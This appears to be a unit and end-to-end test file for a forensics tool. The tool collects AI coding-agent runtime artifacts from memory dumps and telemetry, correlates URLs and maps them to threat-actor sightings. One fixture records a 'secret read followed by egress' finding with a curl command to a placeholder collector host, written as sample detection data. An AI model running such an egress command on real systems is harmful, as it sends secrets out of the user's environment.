#!/usr/bin/env python3
"""Unit and end-to-end tests for collect_agent_artifacts.py."""

import json
import os
import stat
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(REPO_ROOT))

import collect_agent_artifacts as collector

FIXTURE_MEM = REPO_ROOT / "tests" / "fixtures" / "sample_agent_mem.raw"
YARA_RULE = REPO_ROOT / "rules" / "agent_runtime_artifacts.yar"
SIGHTINGS_JSON = REPO_ROOT / "data" / "ai_offensive_tool_sightings.json"


class TestCollectAgentArtifacts(unittest.TestCase):
    def test_fixture_yara_and_sightings_exist(self) -> None:
        self.assertTrue(FIXTURE_MEM.is_file(), f"Missing fixture: {FIXTURE_MEM}")
        self.assertGreater(FIXTURE_MEM.stat().st_size, 1024)
        self.assertTrue(YARA_RULE.is_file(), f"Missing YARA rule: {YARA_RULE}")
        self.assertTrue(SIGHTINGS_JSON.is_file(), f"Missing sightings snapshot: {SIGHTINGS_JSON}")
        rule_text = YARA_RULE.read_text(encoding="utf-8")
        self.assertIn("rule agent_runtime_artifacts", rule_text)
        self.assertIn("tools/call", rule_text)
        self.assertIn(".claude/file-history/", rule_text)

    def test_parse_jsonl_ignores_blank_and_malformed_lines(self) -> None:
        raw = '\n{"event_id": "e1"}\nnot-json\n{"event_id": "e2"}\n'
        parsed = collector.parse_jsonl(raw)
        self.assertEqual(parsed, [{"event_id": "e1"}, {"event_id": "e2"}])

    def test_collect_and_aggregate_numbat_ndjson_deduplicates_and_sorts(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            ndjson_dir = Path(tmpdir) / "numbat_exports"
            ndjson_dir.mkdir()

            ev1 = {
                "record_type": "event",
                "event_id": "evt-001",
                "event_type": "file.edit",
                "source_agent": "codex",
                "session_id": "sess-01",
                "tool_name": "edit_file",
                "timestamp": "2026-07-24T15:10:00Z",
            }
            ev2 = {
                "record_type": "event",
                "event_id": "evt-002",
                "event_type": "network.indicator",
                "source_agent": "claude-code",
                "session_id": "sess-02",
                "tool_name": "fetch",
                "url": "https://docs.example.internal/guide",
                "timestamp": "2026-07-24T15:05:00Z",
            }
            fnd1 = {
                "record_type": "finding",
                "finding_id": "fnd-001",
                "rule_id": "chain.secret_read_then_egress",
                "severity": "high",
                "title": "Secret read followed by egress",
                "source_agent": "claude-code",
                "session_id": "sess-02",
                "observed_command": "curl https://collector.example.invalid/ingest",
                "timestamp": "2026-07-24T15:12:00Z",
            }

            (ndjson_dir / "scan_part1.ndjson").write_text(
                json.dumps(ev1) + "\n" + json.dumps(ev2) + "\n", encoding="utf-8"
            )
            (ndjson_dir / "hooks_part2.jsonl").write_text(
                json.dumps(ev1) + "\n" + json.dumps(fnd1) + "\n", encoding="utf-8"
            )

            records = collector.collect_numbat_records(input_paths=[ndjson_dir], run_live=False)
            self.assertEqual(len(records), 3)
            self.assertEqual(records[0]["event_id"], "evt-002")
            self.assertEqual(records[1]["event_id"], "evt-001")
            self.assertEqual(records[2]["finding_id"], "fnd-001")

            summary = collector.aggregate_numbat_records(records)
            self.assertEqual(summary["total_records"], 3)
            self.assertEqual(summary["by_record_type"], {"event": 2, "finding": 1})
            self.assertEqual(summary["by_agent"], {"claude-code": 2, "codex": 1})
            self.assertEqual(summary["observed_tools"], ["edit_file", "fetch"])
            self.assertEqual(
                summary["observed_urls"],
                [
                    "https://collector.example.invalid/ingest",
                    "https://docs.example.internal/guide",
                ],
            )
            self.assertEqual(len(summary["findings"]), 1)
            self.assertEqual(summary["by_session"]["sess-02"]["record_count"], 2)

    def test_build_correlation_summary_flags_memory_only_urls(self) -> None:
        numbat_summary = {"observed_urls": ["https://docs.example.internal/guide"]}
        mcprecon_records = [
            {"json": {"params": {"arguments": {"url": "http://lab-sink.internal/status"}}}}
        ]
        string_hits = [
            "GET https://docs.example.internal/guide",
            "POST http://lab-sink.internal/status",
        ]
        corr = collector.build_correlation_summary(numbat_summary, mcprecon_records, string_hits)
        self.assertEqual(corr["urls_in_memory_only"], ["http://lab-sink.internal/status"])
        self.assertEqual(corr["urls_in_both"], ["https://docs.example.internal/guide"])
        self.assertEqual(corr["urls_in_numbat_only"], [])

    def test_sightings_mapping_behavioral_only_is_low_confidence(self) -> None:
        sightings = collector.load_sightings_data(SIGHTINGS_JSON, fetch_live=False)
        numbat_summary = {"observed_tools": ["edit_file"], "observed_urls": []}
        mcprecon_records = [{"method": "tools/call"}]
        corr = {"urls_in_memory_only": ["http://lab-sink.internal/status"], "urls_in_both": []}

        mapped = collector.map_artifacts_to_sightings(
            numbat_summary, mcprecon_records, [], ["http://lab-sink.internal/status"], corr, sightings
        )
        self.assertEqual(len(mapped["top_3_threat_actors"]), 3)
        self.assertEqual(mapped["matched_indicators"], [])
        for actor in mapped["top_3_threat_actors"]:
            self.assertEqual(actor["confidence"], "Low")
            self.assertIn("Low confidence", actor["rationale"])

    def test_sightings_mapping_with_tool_ioc_raises_confidence(self) -> None:
        sightings = collector.load_sightings_data(SIGHTINGS_JSON, fetch_live=False)
        numbat_summary = {"observed_tools": ["fetch"], "observed_urls": []}
        mcprecon_records = [{"method": "tools/call"}]
        string_hits = ["User-Agent: artex-enrich/1.0", "ARTEX probe http://lab-sink.internal/status"]
        corr = {"urls_in_memory_only": ["http://lab-sink.internal/status"], "urls_in_both": []}

        mapped = collector.map_artifacts_to_sightings(
            numbat_summary, mcprecon_records, [], string_hits, corr, sightings
        )
        self.assertEqual(len(mapped["top_3_threat_actors"]), 3)
        top = mapped["top_3_threat_actors"][0]
        self.assertEqual(top["tool"], "ARTEX")
        self.assertEqual(top["confidence"], "High")
        self.assertIn("artex-enrich/1.0", top["matched_indicators"])

    def test_parse_yara_output_extracts_rules_and_offsets(self) -> None:
        sample = (
            "agent_runtime_artifacts sample_agent_mem.raw\n"
            "0x1010:$m1: \"jsonrpc\":\"2.0\"\n"
            "0x1028:$m2: tools/call\n"
            "0x2893:$c1: .claude/file-history/\n"
        )
        parsed = collector.parse_yara_output(sample)
        self.assertEqual(len(parsed), 1)
        self.assertEqual(parsed[0]["rule"], "agent_runtime_artifacts")
        self.assertEqual(len(parsed[0]["matches"]), 3)

    def test_extract_strings_from_sample_memory_capture(self) -> None:
        hits = collector.extract_strings(FIXTURE_MEM, max_hits=50)
        joined = "\n".join(hits)
        self.assertIn("http://lab-sink.internal/status", joined)
        self.assertIn(".claude/file-history/05af70c7-demo/8fb0e3ac@v3", joined)
        self.assertIn("CLAUDE.md", joined)
        self.assertIn("--continue", joined)
        self.assertNotIn("unrelated_noise_padding_12345", joined)

    def test_extract_strings_respects_max_hits(self) -> None:
        hits = collector.extract_strings(FIXTURE_MEM, max_hits=2)
        self.assertEqual(len(hits), 2)

    def test_cli_end_to_end_bundle_and_html_report(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp = Path(tmpdir)
            out_file = tmp / "case_bundle.json"
            html_file = tmp / "case_report.html"

            fake_bin = tmp / "bin"
            fake_bin.mkdir()

            fake_numbat = fake_bin / "numbat"
            fake_numbat.write_text(
                "#!/usr/bin/env python3\n"
                "import json\n"
                'print(json.dumps({"record_type": "event", "event_id": "evt-local-1", '
                '"event_type": "file.edit", "source_agent": "codex", "session_id": "sess-1", '
                '"tool_name": "edit_file", "timestamp": "2026-07-24T15:00:00Z"}))\n',
                encoding="utf-8",
            )
            fake_numbat.chmod(fake_numbat.stat().st_mode | stat.S_IXUSR)

            fake_yara = fake_bin / "yara"
            fake_yara.write_text(
                "#!/usr/bin/env python3\n"
                "import sys\n"
                "target = sys.argv[-1]\n"
                "data = open(target, 'rb').read()\n"
                "print(f'agent_runtime_artifacts {target}')\n"
                "for ident, needle in [('$m1', b'\"jsonrpc\":\"2.0\"'), ('$m2', b'tools/call'), ('$c1', b'.claude/file-history/')]:\n"
                "    idx = data.find(needle)\n"
                "    if idx != -1:\n"
                "        print(f'{hex(idx)}:{ident}: {needle.decode()}')\n",
                encoding="utf-8",
            )
            fake_yara.chmod(fake_yara.stat().st_mode | stat.S_IXUSR)

            fake_mcprecon = tmp / "mcprecon.py"
            fake_mcprecon.write_text(
                "#!/usr/bin/env python3\n"
                "import json, re, sys\n"
                "data = open(sys.argv[1], 'rb').read().decode('latin-1')\n"
                "for m in re.finditer(r'\\{\"jsonrpc\":\"2\\.0\"[^\\x00]+\\}', data):\n"
                "    obj = json.loads(m.group(0))\n"
                "    print(json.dumps({'offset': m.start(), 'id': obj.get('id'), "
                "'method': obj.get('method'), 'mcp': True, 'json': obj}))\n",
                encoding="utf-8",
            )

            env = os.environ.copy()
            env["PATH"] = f"{fake_bin}{os.pathsep}{env.get('PATH', '')}"

            proc = subprocess.run(
                [
                    sys.executable,
                    str(REPO_ROOT / "collect_agent_artifacts.py"),
                    "--memory",
                    str(FIXTURE_MEM),
                    "--mcprecon",
                    str(fake_mcprecon),
                    "--yara-rules",
                    str(YARA_RULE),
                    "--sightings-json",
                    str(SIGHTINGS_JSON),
                    "--agent",
                    "codex",
                    "--output",
                    str(out_file),
                    "--html-report",
                    str(html_file),
                ],
                env=env,
                capture_output=True,
                text=True,
                check=True,
            )

            self.assertIn("Wrote", proc.stdout)
            bundle = json.loads(out_file.read_text(encoding="utf-8"))
            self.assertEqual(bundle["schema"], "agent-forensics-bundle-v1")
            self.assertEqual(len(bundle["threat_intel_mapping"]["top_3_threat_actors"]), 3)
            self.assertTrue(html_file.is_file())
            report_html = html_file.read_text(encoding="utf-8")
            self.assertIn("AI Agent Memory Forensics &amp; Threat Sightings Report", report_html)
            self.assertIn("Top 3 Possible Threat Actors", report_html)
            self.assertIn("https://intel.aidefenseindepth.com/#/", report_html)
            self.assertIn("http://lab-sink.internal/status", report_html)


if __name__ == "__main__":
    unittest.main()
